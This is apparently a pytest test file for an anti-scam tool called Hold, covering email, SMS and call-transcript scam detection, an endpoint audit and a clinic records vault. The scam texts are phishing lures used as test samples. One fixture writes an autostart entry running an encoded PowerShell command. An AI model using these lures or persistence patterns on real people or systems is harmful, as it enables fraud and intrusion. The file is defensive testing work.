    fixture = (Path(__file__).parent / "fixtures" / "qr-upi.png").read_bytes()
    def fake_fetch(url):
        return {"status": 200, "headers": {"content-type": "image/png"}, "body": fixture}
    codes, checked = decode_remote_qr_images(["https://images.example/qr.png"], fake_fetch)
    assert checked == 1 and codes and "acme.supplies@upi" in codes[0]["text"]
    # Private or failing fetch is skipped, not fatal.
    codes2, checked2 = decode_remote_qr_images(["http://127.0.0.1/x"], lambda u: {"status": 500, "headers": {}, "body": b""})
    assert codes2 == [] and checked2 == 0


def test_ai_style_detector_shows_cues_without_claiming_proof():
    from hold.aidetect import detect_ai_style
    r = detect_ai_style("I hope this email finds you well. I wanted to reach out to delve into a seamless solution. Furthermore, please do not hesitate to contact us. Thank you for your time and consideration.")
    assert r["level"] in ("medium", "high") and r["score"] >= 3
    assert "not proof" in r["note"]
    plain = detect_ai_style("Please pay invoice 4471 today to account 0123456789 at Zenith Bank.")
    assert plain["level"] == "low"


def test_sms_and_call_text_checker_flags_secret_and_remote_access():
    from hold.textguard import analyze_message
    r = analyze_message("Your account will be blocked. Send me the 6-digit OTP now and install AnyDesk so I can help you.", kind="call", phone="08030000000")
    codes = {f["code"] for f in r["findings"]}
    assert r["verdict"] == "HOLD" and "asks_for_secret" in codes and "remote_access" in codes
    assert r["caller_note"] and "cannot check who is calling" in r["caller_note"]
    clean = analyze_message("Your parcel will arrive tomorrow between 9 and 11 am.", kind="sms")
    assert clean["verdict"] == "OK"


def test_endpoint_audit_flags_world_readable_store_and_startup_script(tmp_path):
    from hold.endpoint import audit_endpoint
    home = tmp_path / "home"
    cookie = home / ".config/google-chrome/Default/Cookies"
    cookie.parent.mkdir(parents=True)
    cookie.write_bytes(b"not read")
    cookie.chmod(0o644)
    auto = home / ".config/autostart/x.desktop"
    auto.parent.mkdir(parents=True)
    auto.write_text("[Desktop Entry]\nExec=powershell -enc AAAA\n")
    r = audit_endpoint(home=str(home), proc_dir=str(tmp_path / "noproc"))
    codes = {f["code"] for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert "endpoint_world_readable" in codes and "endpoint_startup_script" in codes
    assert "did not decrypt" in r["note"]


def test_message_web_page_and_cli(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app
    from hold.cli import main
    c = TestClient(create_app(str(tmp_path), online=False))
    page = c.get("/message")
    assert page.status_code == 200 and "Check message" in page.text
    import re
    tok = re.search(r'name="csrf_token" value="([^"]+)"', page.text).group(1)
    r = c.post("/message", data={"text": "Send your PIN now", "kind": "sms", "phone": "", "csrf_token": tok})
    assert r.status_code == 200 and "Someone asks for a code" in r.text and "AI writing style check" in r.text
    assert main(["message", "Send your PIN now", "--kind", "sms"]) == 2


def test_legitimate_sms_otp_and_bank_alert_are_not_false_flagged():
    from hold.textguard import analyze_message
    cases = [
        "Your verification code is 482913. Do not share it with anyone.",
        "482913 is your OTP. Never share this code with anyone, including staff.",
        "Do not share this code with anyone. Your code is 123456.",
        "Alert: A debit of NGN 12,500 was made on your account ending 1234 at Shoprite. If this was not you, call 0700 000 0000.",
        "Your parcel will arrive tomorrow between 9 and 11 am. Reply STOP to opt out.",
        "Reminder: your appointment with Dr Bello is on Thursday at 10:30 am. Reply YES to confirm.",
    ]
    for text in cases:
        r = analyze_message(text, kind="sms")
        assert r["verdict"] == "OK", (text, r)


def test_call_transcripts_for_otp_digits_card_details_and_remote_access_are_held():
    from hold.textguard import analyze_message
    t1 = ("Good morning, am I speaking with Mr Awoyo? I am from the bank customer care. There is a fraud transfer of 45,000 naira on your account. "
          "To reverse it, I need you to give me the four digits sent to your phone now. Do not tell anyone, it is a bank secret.")
    r1 = analyze_message(t1, kind="call", phone="08030000000")
    assert r1["verdict"] == "HOLD" and "asks_for_secret" in [f["code"] for f in r1["findings"]]
    t2 = "Hello, this is the fraud team. Please tell me the last four digits of your card and the CVV so I can block the transaction."
    r2 = analyze_message(t2, kind="call")
    assert r2["verdict"] == "HOLD" and "asks_for_secret" in [f["code"] for f in r2["findings"]]
    t3 = "Please allow me to connect to your phone using QuickSupport so I can help you."
    r3 = analyze_message(t3, kind="call")
    assert r3["verdict"] == "HOLD" and "remote_access" in [f["code"] for f in r3["findings"]]
    good = "Hello, this is Tunde from Acme Supplies. The invoice for 850,000 naira is due on Friday. Please confirm if you received it by email."
    assert analyze_message(good, kind="call")["verdict"] == "OK"


def test_ip_provider_uses_real_network_name(monkeypatch):
    from hold.iploc import lookup_ip
    import httpx
    class FakeResp:
        status_code = 200
        def json(self):
            return {"success": True, "city": "Paris", "region": "Ile-de-France", "country": "France",
                    "connection": {"asn": 200484, "isp": "Brevo SAS", "org": "IP addresses are assigned statically", "domain": "brevo.com"},
                    "security": {"proxy": False, "vpn": False, "tor": False, "relay": False}}
    monkeypatch.setattr(httpx, "get", lambda *a, **k: FakeResp())
    r = lookup_ip("77.32.148.28")
    assert r["ok"] is True
    assert r["provider"] == "Brevo SAS"
    assert r["datacenter"] is True
    assert "email delivery service" in r["note"] and "Brevo SAS" in r["note"]


def test_headerless_paste_is_checked_with_clear_note():
    from hold.engine import analyze
    r = analyze(b"Dear customer, sign in and verify your password now: http://gtbank-verify-login.example/restore", suppliers=[], online=False)
    assert r["verdict"] == "CHECK"
    codes = [f["code"] for f in r["findings"]]
    assert "no_headers" in codes
    note = [f for f in r["findings"] if f["code"] == "no_headers"][0]
    assert "From header" in note["detail"]


def test_bank_impersonation_names_the_bank_and_domain():
    from hold.engine import analyze
    eml = b'From: "GTBank Security" <odunayoawoyo@12184529.brevosend.com>\r\nSubject: Urgent: GTBank login blocked\r\nDate: Tue, 15 Dec 2026 15:18:34 +0000\r\nMessage-ID: <gt@example.com>\r\n\r\nDear customer, verify your password now: http://gtbank-verify-login.example/restore'
    r = analyze(eml, suppliers=[], online=False)
    assert r["verdict"] == "HOLD"
    assert r["headline"] == "This is not from GTBank. Do not click or reply."
    assert any("used the GTBank name" in x and "12184529.brevosend.com" in x for x in r["summary"])
    f = [x for x in r["findings"] if x["code"] == "bank_name_mismatch"][0]
    assert f["title"].startswith("The display name says GTBank, but the domain is")
    assert "GTBank does not send from 12184529.brevosend.com" in f["detail"]


def test_gmail_network_note_explains_server_location(monkeypatch):
    from hold.iploc import lookup_ip
    import httpx
    class FakeResp:
        status_code = 200
        def json(self):
            return {"success": True, "city": "Helsinki", "region": "Uusimaa", "country": "Finland",
                    "connection": {"asn": 15169, "isp": "Google LLC", "org": "Google LLC", "domain": "google.com"},
                    "security": {"proxy": False, "vpn": False, "tor": False, "relay": False}}
    monkeypatch.setattr(httpx, "get", lambda *a, **k: FakeResp())
    r = lookup_ip("209.85.214.176")
    assert r["provider"] == "Google LLC"
    assert r["webmail"] is True
    assert r["datacenter"] is True
    assert "Gmail" in r["note"] and "does not prove the sender is in Finland" in r["note"]
    assert "Google LLC" in r["note"]


# --- forwarded mail and collaboration invites ---

def _forwarded_mail(inner_from, subject, body):
    msg = EmailMessage()
    msg["From"] = "Forwarder <forwarder@example.com>"
    msg["To"] = "owner@example.com"
    msg["Subject"] = "Fwd: " + subject
    msg["Date"] = "Tue, 15 Dec 2026 23:09:21 +0100"
    msg.set_content("---------- Forwarded message ---------\r\n"
                    "From: %s\r\n"
                    "Date: Tue, 15 Dec 2026 at 23:08\r\n"
                    "Subject: %s\r\n"
                    "To: <forwarder@example.com>\r\n\r\n%s" % (inner_from, subject, body))
    return msg.as_bytes()


def test_parse_forwarded_headers_from_quoted_text():
    raw = _forwarded_mail("Slack <no-reply-abc@slack.com>", "Invite to Slack", "Body")
    doc = parse_email(raw)
    assert doc.from_addr == "forwarder@example.com"
    assert doc.forwarded["from_addr"] == "no-reply-abc@slack.com"
    assert doc.forwarded["from_domain"] == "slack.com"
    assert doc.forwarded["from_name"] == "Slack"


def test_forwarded_slack_invite_with_evernote_lure_is_held():
    body = (
        "Kayla Ruhle has invited you to edit a document in Slack\r\n"
        "Writing business proposals for online reading\r\n"
        "https://share.evernote.com/note/29b27685-3d4d-1f38-432e-1acc7aede4c4\r\n"
        "Accept Invitation\r\n"
        "https://join.slack.com/t/workspace87a4-73e6219/invite/enQtMTI5MTA0MzQ1\r\n"
        "Free and no setup required.\r\n"
        "This invitation expires in *30* days.\r\n"
        "Invited by denis675210@corporgltd01.buzz. Once you join, visit the workspace any time at https://workspace87a4-73e6219.slack.com/.\r\n"
        "Our Blog https://slackhq.com | Policies https://slack.com/legal\r\n"
    )
    raw = _forwarded_mail("Slack <no-reply-abc@slack.com>",
                          "Kayla Ruhle has invited you to edit a document in Slack", body)
    r = analyze(raw, online=False, filename="forwarded-slack-lure.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert r["score"] >= 40
    assert codes["risky_inviter"]["severity"] == "high"
    assert codes["cross_service_document"]["severity"] == "high"
    assert codes["random_workspace"]["severity"] == "low"
    assert codes["link_mismatch"]["severity"] in ("low", "medium")
    assert "from slack.com" in codes["link_mismatch"]["detail"]
    assert all("gmail.com" not in f["detail"] for f in r["findings"])
    assert r["forwarded"]["from_domain"] == "slack.com"
    assert any("Forwarded message" in s for s in r["summary"])


def test_clean_forwarded_slack_invite_is_not_flagged():
    body = (
        "Alice has invited you to join the Acme workspace on Slack.\r\n"
        "Accept Invitation\r\n"
        "https://join.slack.com/t/acme-team/invite/enQtMTI5MTA0MzQ1\r\n"
        "Visit the workspace any time at https://acme-team.slack.com/.\r\n"
        "Invited by alice@acme.com.\r\n"
        "Policies https://slack.com/legal | Help Center https://slack.com/help\r\n"
    )
    raw = _forwarded_mail("Slack <no-reply-abc@slack.com>",
                          "Alice has invited you to join the Acme workspace on Slack", body)
    r = analyze(raw, online=False, filename="forwarded-slack-clean.eml")
    codes = {f["code"] for f in r["findings"]}
    assert r["verdict"] == "OK"
    assert not ({"risky_inviter", "cross_service_document", "random_workspace", "link_mismatch"} & codes)


# --- brand mimicry and document lures without a forward ---

def test_fake_slack_invite_from_lookalike_domain_is_held():
    body = (
        "Kayla Ruhle has invited you to edit a document in Slack.\r\n"
        "https://share.evernote.com/note/29b27685-3d4d-1f38-432e-1acc7aede4c4\r\n"
        "Accept Invitation https://join.slack.com/t/workspace87a4-73e6219/invite/abc\r\n"
        "Invited by denis675210@corporgltd01.buzz.\r\n"
        "Open the workspace https://workspace87a4-73e6219.slack.com/\r\n"
    )
    raw = _plain_email("Slack <no-reply@slack-invite.top>",
                       "Kayla Ruhle has invited you to edit a document in Slack", body)
    r = analyze(raw, suppliers=[], online=False, filename="fake-slack.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert codes["brand_impersonation"]["severity"] == "high"
    assert codes["brand_domain_imitation"]["severity"] == "high"
    assert codes["risky_inviter"]["severity"] == "high"
    assert codes["cross_service_document"]["severity"] == "high"
    assert codes["random_workspace"]["severity"] == "low"


def test_fake_microsoft_sharepoint_document_lure_is_held():
    body = (
        "You have been invited to view a document on SharePoint.\r\n"
        "Open the document: https://sharepoint-doc.top/view/48291\r\n"
        "This link expires in 24 hours.\r\n"
    )
    raw = _plain_email("Microsoft SharePoint <share@sharepoint-doc.top>",
                       "Document shared with you", body)
    r = analyze(raw, suppliers=[], online=False, filename="fake-sharepoint.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert codes["brand_impersonation"]["severity"] == "high"
    assert codes["brand_domain_imitation"]["severity"] in ("high", "medium")


def test_fake_paypal_suspension_from_lookalike_domain_is_held():
    body = (
        "We noticed unusual activity on your account. Your account will be suspended in 24 hours. "
        "Verify your identity now: https://paypal-verify.top/secure/confirm\r\n"
    )
    raw = _plain_email("PayPal Security <security@paypal-verify.top>",
                       "Your account will be suspended", body)
    r = analyze(raw, suppliers=[], online=False, filename="fake-paypal.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert codes["brand_impersonation"]["severity"] == "high"
    assert codes["brand_domain_imitation"]["severity"] == "high"
    assert codes["credential_lure"]["severity"] in ("medium", "high")


def test_fake_dhl_delivery_lure_is_held():
    body = (
        "Your DHL parcel is on hold. Confirm your address and pay the customs fee now: "
        "https://dhl-tracking.shop/confirm?id=8831\r\n"
    )
    raw = _plain_email("DHL Express <tracking@dhl-tracking.shop>",
                       "Your parcel is waiting for you", body)
    r = analyze(raw, suppliers=[], online=False, filename="fake-dhl.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert r["verdict"] == "HOLD"
    assert codes["brand_impersonation"]["severity"] == "high"
    assert codes["brand_domain_imitation"]["severity"] in ("high", "medium")


def test_link_text_claims_brand_but_opens_other_domain_is_held():
    body = (
        "Your payment needs a quick check.\r\n"
        "Open in PayPal https://pay-check-portal.example/login\r\n"
    )
    raw = _plain_email("Billing Team <billing@pay-check-portal.example>",
                       "Payment check", body,
                       '<p>Your payment needs a quick check.</p><a href="https://pay-check-portal.example/login">Open in PayPal</a>')
    r = analyze(raw, suppliers=[], online=False, filename="brand-link.eml")
    codes = {f["code"]: f for f in r["findings"]}
    assert codes["link_text_brand"]["severity"] == "high"
    assert r["verdict"] == "HOLD"


def test_clean_forwarded_slack_invite_from_real_address_stays_ok():
    body = (
        "Alice has invited you to join the Acme workspace on Slack.\r\n"
        "Accept Invitation https://join.slack.com/t/acme-team/invite/abc\r\n"
        "Visit https://acme-team.slack.com/\r\n"
        "Invited by alice@acme.com.\r\n"
        "Policies https://slack.com/legal\r\n"
    )
    raw = _plain_email("Slack <no-reply@slack.com>",
                       "Alice has invited you to join the Acme workspace on Slack", body)
    r = analyze(raw, suppliers=[], online=False, filename="clean-slack.eml")
    assert r["verdict"] == "OK"
    assert not r["findings"]


def test_clean_brand_senders_and_google_docs_link_are_ok():
    cases = [
        ("Microsoft <account@microsoft.com>", "Document shared with you", "A document was shared with you on SharePoint. Open the document https://acme.sharepoint.com/doc/abc"),
        ("PayPal <service@paypal.com>", "Your receipt", "Thank you. View your receipt https://www.paypal.com/receipt/123"),
        ("DHL <tracking@dhl.com>", "Delivery update", "Your parcel is on the way. Track https://www.dhl.com/track/123"),
        ("Lucy <lucy@acme.com>", "Alice shared a document with you", "Open in Google Docs https://docs.google.com/document/d/abc"),
    ]
    for sender, subject, body in cases:
        msg = EmailMessage()
        msg["From"] = sender
        msg["To"] = "owner@example.com"
        msg["Subject"] = subject
        msg.set_content(body)
        r = analyze(msg.as_bytes(), suppliers=[], online=False)
        assert r["verdict"] == "OK", (sender, subject, r["findings"])


# --- Hold's own notices are trusted only when signed and from a Hold address ---

def _pass_auth(monkeypatch, engine):
    monkeypatch.setattr(engine, "check_spf", lambda *a, **k: {"result": "pass", "domain": "brevosend.com", "record": "", "detail": "", "checked_ip": ""})
    monkeypatch.setattr(engine, "check_dkim", lambda *a, **k: {"status": "pass", "domain": "brevosend.com", "selector": "s1", "detail": "", "signatures": 1})
    monkeypatch.setattr(engine, "check_dmarc", lambda *a, **k: {"found": True, "policy": "reject", "pass": True, "detail": "", "aligned_spf": True, "aligned_dkim": True, "record": "", "domain": "brevosend.com", "rua": ""})
    monkeypatch.setattr(engine, "rdap_info", lambda *a, **k: {"ok": False, "age_days": None, "created": "", "registrar": "", "error": "test"})
    monkeypatch.setattr(engine, "lookup_ip", lambda *a, **k: {"ip": "", "ok": False, "city": "", "region": "", "country": "", "provider": "", "asn": "", "datacenter": False, "webmail": False, "proxy": False, "note": ""})


def test_hold_own_email_is_ok_not_check(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    msg = (
        b"From: Hold <odunayoawoyo@12184529.brevosend.com>\r\n"
        b"Reply-To: odunayoawoyo@gmail.com\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: Your Hold workspace is ready\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b'<p>Your workspace is ready.</p><p><a href="https://hold-woad.vercel.app/team">Open your workspace</a></p>'
        b"<p>Sign in with your password to open your account.</p>"
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    assert report["own_mail"] is True
    assert report["verdict"] == "OK"
    assert report["score"] == 0
    assert report["findings"] == []
    assert "Hold" in report["headline"]


def test_hold_own_email_without_passing_auth_is_not_trusted():
    from hold import engine
    msg = (
        b"From: Hold <odunayoawoyo@12184529.brevosend.com>\r\n"
        b"Reply-To: odunayoawoyo@gmail.com\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: Your Hold workspace is ready\r\n\r\n"
        b'<p><a href="https://hold-woad.vercel.app/team">Open your workspace</a></p>'
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=False)
    assert report.get("own_mail") is False
    assert report["findings"]


def test_other_brevo_sender_is_not_a_hold_notice():
    from hold import engine
    msg = (
        b"From: Hold <attacker@12184529.brevosend.com>\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: Your Hold workspace is ready\r\n\r\n"
        b'<p><a href="https://hold-woad.vercel.app/team">Open your workspace</a></p>'
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=False)
    assert report.get("own_mail") is False
    assert report["findings"]


def test_hold_own_email_needs_passing_auth_when_online():
    from hold.engine import _is_own_mail
    class Doc:
        from_addr = "odunayoawoyo@12184529.brevosend.com"
    assert _is_own_mail(Doc(), True, True) is True
    assert _is_own_mail(Doc(), False, True) is False
    assert _is_own_mail(Doc(), False, False) is False


# --- welcome email ---

def test_welcome_email_is_designed_and_has_workspace_link(monkeypatch):
    from hold import mailer
    seen = {}
    monkeypatch.setattr(mailer, "send_email", lambda to, subject, html_body, text_body="", tags=None: seen.update(
        {"to": to, "subject": subject, "html": html_body, "text": text_body, "tags": tags}) or {"sent": True})
    org = {"id": "ORG-ABC123", "name": "Lagoon Clinic & Lab"}
    user = {"name": "Ada Obi", "email": "ada@lagoon.ng"}
    out = mailer.send_welcome_email(org, user)
    assert out["sent"] is True
    assert seen["to"] == "ada@lagoon.ng"
    assert seen["subject"] == "Your Hold workspace is ready"
    html = seen["html"]
    assert "Your workspace is ready." in html
    assert "Lagoon Clinic &amp; Lab" in html
    assert "ORG-ABC123" in html
    assert 'href="https://hold-woad.vercel.app/team"' in html
    assert "Open your workspace" in html
    assert "25 checks a day" in html
    assert "Save a supplier" in html
    assert "Ada" in html
    assert "Lagoon Clinic & Lab" in seen["text"]
    assert "https://hold-woad.vercel.app/team" in seen["text"]
    assert seen["tags"] == ["hold-welcome"]


def test_welcome_email_escapes_names(monkeypatch):
    from hold import mailer
    seen = {}
    monkeypatch.setattr(mailer, "send_email", lambda to, subject, html_body, text_body="", tags=None: seen.update({"html": html_body}) or {"sent": True})
    mailer.send_welcome_email({"name": "<script>x</script>", "id": "ORG-1"}, {"name": "A <b>B</b>", "email": "a@b.co"})
    assert "<script>" not in seen["html"]
    assert "&lt;script&gt;" in seen["html"]


def test_sms_scam_is_caught_and_legit_otp_is_ok():
    from hold.textguard import analyze_message
    scam = analyze_message("Your GTBank account is blocked. Verify your password now at http://gtbank-verify-login.example/restore")
    assert scam["verdict"] == "HOLD"
    codes = {f["code"] for f in scam["findings"]}
    assert "asks_for_secret" in codes and "brand_link_mismatch" in codes and "bank_impersonation" in codes
    locked = analyze_message("Dear customer, your account has been locked. Verify your identity at https://www.gtbank.com/verify")
    assert locked["verdict"] == "CHECK"
    otp = analyze_message("Your GTBank code is 123456. Do not share this code with anyone.")
    assert otp["verdict"] == "OK" and otp["findings"] == []
    alert = analyze_message("GTBank: Debit of NGN 5,000.00 on your account. Visit https://www.gtbank.com")
    assert alert["verdict"] == "OK" and alert["findings"] == []


def test_site_basics_head_robots_sitemap_favicon_and_cache(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    c = TestClient(create_app(str(tmp_path), online=False))
    for path in ["/", "/healthz", "/cases", "/devices", "/limits", "/hospitals", "/message", "/team", "/vault/login", "/robots.txt", "/sitemap.xml", "/favicon.ico"]:
        get = c.get(path)
        head = c.head(path)
        assert get.status_code == 200, path
        assert head.status_code == 200, path
        assert get.headers.get("cache-control") == "no-store", path
    robots = c.get("/robots.txt").text
    assert "Sitemap: https://hold-woad.vercel.app/sitemap.xml" in robots and "Disallow: /team" in robots
    site = c.get("/sitemap.xml").text
    assert "<urlset" in site and "/hospitals</loc>" in site and "/message</loc>" in site
    page = c.get("/").text
    assert 'rel="icon"' in page and '/static/logo.png' in page
    assert c.get("/favicon.ico").headers["content-type"].startswith("image/")


def test_login_lockout_after_repeated_wrong_passwords(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app
    from hold.team import Team
    from hold.vault import Vault
    from hold import config

    monkeypatch.delenv("HOLD_API_KEY", raising=False)
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    tok = _csrf(c.get("/team").text)
    for i in range(5):
        r = c.post("/team/login", data={"email": "owner@apex.ng", "password": "wrongpass", "csrf_token": tok}, follow_redirects=False)
        assert r.status_code == 401
    r = c.post("/team/login", data={"email": "owner@apex.ng", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 429 and "Too many tries" in r.text
    # A different email is not locked by this attempt
    r2 = c.post("/team/login", data={"email": "other@apex.ng", "password": "wrongpass", "csrf_token": tok}, follow_redirects=False)
    assert r2.status_code == 401


def test_unknown_page_has_friendly_404_and_api_keeps_json(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    c = TestClient(create_app(str(tmp_path), online=False))
    r = c.get("/no-such-page")
    assert r.status_code == 404 and "This page does not exist" in r.text and "Open Hold" in r.text
    assert r.headers.get("cache-control") == "no-store"
    h = c.head("/no-such-page")
    assert h.status_code == 404
    api = c.get("/api/v1/nope")
    assert api.status_code in (401, 404)
    if api.status_code == 404:
        assert api.headers["content-type"].startswith("application/json")


def test_sms_false_positive_guards_and_offer_checks():
    from hold.textguard import analyze_message
    for text in [
        "I miss you, you wont believe what happened today.",
        "Tell that man of mine two pints of carlin in ten minutes please.",
        "How much it will cost approx . Per month.",
        "Send me the new number when you change your phone.",
    ]:
        assert analyze_message(text)["verdict"] == "OK", text
    offer = analyze_message("SIX chances to win CASH! txt CSH11 and send to 87575. Cost 150p/day")
    assert offer["verdict"] == "CHECK"
    codes = {f["code"] for f in offer["findings"]}
    assert "prize_bait" in codes and "paid_text_service" in codes
    loan = analyze_message("Instant loan of NGN 50,000 no collateral. Apply today.")
    assert loan["verdict"] == "CHECK" and any(f["code"] == "loan_offer" for f in loan["findings"])


def test_vault_vitals_audit_paging_and_staff_login(tmp_path):
    from fastapi.testclient import TestClient
    from hold.vault import Vault
    from hold.web import create_app

    v = Vault(tmp_path)
    v.create_user("admin@clinic.ng", "Admin", "admin", "strongpass1x")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    ip = {"x-forwarded-for": "102.89.32.7, 10.0.0.1"}
    tok = _csrf(c.get("/vault/login").text)
    r = c.post("/vault/login", data={"email": "admin@clinic.ng", "password": "strongpass1x", "csrf_token": tok}, headers=ip, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/vault/records")
    assert "site-footer" in page.text and "Open workspace" not in page.text
    assert "Sign out" in page.text and 'href="/vault/audit"' in page.text
    r = c.get("/vault/records/new")
    for field in ('name="height_cm"', 'name="weight_kg"', 'name="bp"', 'name="pulse"', 'name="temp_c"', 'name="spo2"', 'name="resp_rate"'):
        assert field in r.text
    tok = _csrf(r.text)
    r = c.post("/vault/records/new", data={
        "csrf_token": tok, "full_name": "Ada Obi", "sex": "Female", "dob": "1990-05-01",
        "height_cm": "168.5", "weight_kg": "64.2", "bp": "118/76", "pulse": "72", "temp_c": "36.7",
        "spo2": "98", "resp_rate": "16", "visit_note": "first"}, headers=ip, follow_redirects=False)
    assert r.status_code == 303
    code = r.headers["location"].rsplit("/", 1)[-1]
    rec = c.get("/vault/records/" + code, headers=ip)
    for value in ("168.5", "64.2", "118/76", "72", "36.7", "98", "16", "Vitals and measurements"):
        assert value in rec.text
    assert "Ada Obi" in c.get("/vault/records").text

    for i in range(15):
        v.append_audit("audit@clinic.ng", "note_added", "P-00001", "row %d" % i, actor_name="Checker", ip="8.8.8.8")
    audit = c.get("/vault/audit?per_page=10", headers=ip)
    assert "Healthy" in audit.text and "Log integrity" in audit.text
    assert audit.text.count('data-l="Time"') == 10
    assert "Showing 1–10 of" in audit.text
    assert "8.8.8.8" in audit.text and "Checker" in audit.text
    assert 'value="1000"' in audit.text and 'value="10"' in audit.text
    assert "Page 1 of" in audit.text
    many = c.get("/vault/audit?per_page=1000", headers=ip)
    import re as _re
    total = int(_re.search(r"Showing \d+–\d+ of (\d+) entries", audit.text).group(1))
    assert total >= 20
    assert many.text.count('data-l="Time"') == total
    assert "102.89.32.7" in many.text and "Admin" in many.text
    assert "10.0.0.1" not in many.text
    bad = c.get("/vault/audit?per_page=5000", headers=ip)
    assert bad.status_code == 200 and bad.text.count('data-l="Time"') == 20

    tok = _csrf(audit.text)
    add = c.post("/vault/users", data={"csrf_token": tok, "email": "doc@clinic.ng", "name": "Dr Ada", "role": "doctor", "password": "strongpass1x"}, headers=ip, follow_redirects=False)
    assert add.status_code == 303 and "msg=User+added" in add.headers["location"]
    new = TestClient(app)
    tok2 = _csrf(new.get("/vault/login").text)
    r2 = new.post("/vault/login", data={"email": "doc@clinic.ng", "password": "strongpass1x", "csrf_token": tok2}, headers={"x-forwarded-for": "41.58.1.9"}, follow_redirects=False)
    assert r2.status_code == 303
    rec2 = new.get("/vault/records")
    assert rec2.status_code == 200 and "Dr Ada" in rec2.text and "Ada Obi" in rec2.text
    assert 'href="/vault/audit"' not in rec2.text
    assert new.get("/vault/audit", follow_redirects=False).status_code == 403
    assert new.get("/vault/records/" + code).status_code == 200
    audit2 = c.get("/vault/audit", headers=ip)
    assert "Dr Ada" in audit2.text and "41.58.1.9" in audit2.text and "Healthy" in audit2.text


def test_vault_old_audit_chain_still_verifies_after_new_entries(tmp_path):
    import hashlib
    import sqlite3
    from hold.vault import Vault

    v = Vault(tmp_path)
    ts = "2026-12-15T10:00:00Z"
    prev = "0" * 64
    body = "|".join([prev, ts, "old@clinic.ng", "sign_in", "old@clinic.ng", ""])
    digest = hashlib.sha256(body.encode("utf-8")).hexdigest()
    con = sqlite3.connect(str(tmp_path / "vault.db"))
    con.execute("INSERT INTO audit (ts, actor, action, subject, detail, prev_hash, hash) VALUES (?,?,?,?,?,?,?)",
                (ts, "old@clinic.ng", "sign_in", "old@clinic.ng", "", prev, digest))
    con.commit()
    con.close()
    v.append_audit("new@clinic.ng", "chart_viewed", "P-00001", "version=1", actor_name="New Person", ip="102.1.2.3")
    chain = v.verify_audit()
    assert chain["ok"] is True and chain["entries"] == 2


def test_vault_shared_backup_downloads_encrypted_snapshot(tmp_path):
    import json
    import sqlite3
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from hold.vault import Vault

    v = Vault(tmp_path)
    v.create_user("admin@clinic.ng", "Admin", "admin", "strongpass1x")
    actor = v.auth("admin@clinic.ng", "strongpass1x")
    v.register_patient(actor, {"full_name": "Ada Obi", "height_cm": "168"})

    def conn():
        con = sqlite3.connect(str(tmp_path / "vault.db"))
        con.row_factory = sqlite3.Row
        return con

    v.db_url = "postgres://shared"
    v.connect = conn
    info = v.backup(actor)
    assert info["file"].endswith(".holdbak")
    assert info["sha256"] and len(info["blob"]) == info["bytes"]
    plain = AESGCM(v.key).decrypt(info["blob"][:12], info["blob"][12:], b"hold-vault-backup")
    dump = json.loads(plain.decode("utf-8"))
    assert dump["format"] == "hold-vault-backup-v1"
    assert [u["email"] for u in dump["tables"]["users"]] == ["admin@clinic.ng"]
    assert len(dump["tables"]["patients"]) == 1
    assert isinstance(dump["tables"]["users"][0]["salt"], dict)
    assert any(b["path"] == info["file"] for b in dump["tables"]["backups"]) is False
    assert v.backups()[0]["path"] == info["file"]
    assert v.verify_audit()["ok"] is True


def test_vault_shared_restore_round_trip(tmp_path):
    import sqlite3
    from hold.vault import Vault, VaultError

    v = Vault(tmp_path)
    v.create_user("admin@clinic.ng", "Admin", "admin", "strongpass1x")
    actor = v.auth("admin@clinic.ng", "strongpass1x")
    v.register_patient(actor, {"full_name": "Ada Obi", "height_cm": "168"})

    def conn():
        con = sqlite3.connect(str(tmp_path / "vault.db"))
        con.row_factory = sqlite3.Row
        return con

    v.db_url = "postgres://shared"
    v.connect = conn
    blob = v.backup(actor)["blob"]

    v.register_patient(actor, {"full_name": "Second Patient"})
    assert len(v.list_patients(actor)) == 2
    info = v.restore_shared(actor, blob)
    assert info["patients"] == 1 and info["users"] == 1
    patients = v.list_patients(actor)
    assert len(patients) == 1 and patients[0]["name"] == "Ada Obi"
    assert v.auth("admin@clinic.ng", "strongpass1x") is not None
    assert v.verify_audit()["ok"] is True
    with pytest.raises(VaultError):
        v.restore_shared(actor, b"not a backup")
    with pytest.raises(VaultError):
        v.restore_shared(actor, blob[:len(blob) // 2] + b"xx")


def test_privacy_page_is_public(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    c = TestClient(create_app(str(tmp_path), online=False))
    r = c.get("/privacy")
    assert r.status_code == 200 and "privacy notice" in r.text.lower() and "Check with Hold" in r.text
    assert c.head("/privacy").status_code == 200
    assert "/privacy" in c.get("/sitemap.xml").text


def test_mailbox_watch_all_scope_checks_old_mail_in_batches(tmp_path):
    from hold.team import Team
    from hold.watches import run_watch

    class FakeIMAP:
        def __init__(self, mails):
            self.mails = mails
            self.searches = []
        def select(self, box):
            return ("OK", [b"1"])
        def uid(self, cmd, *args):
            if cmd == "search":
                self.searches.append(args[-1])
                return ("OK", [b" ".join(str(k).encode() for k in sorted(self.mails))])
            if cmd == "fetch":
                uid = int(args[0])
                if uid in self.mails:
                    return ("OK", [(b"1 (RFC822)", self.mails[uid])])
            return ("OK", [b""])
        def logout(self):
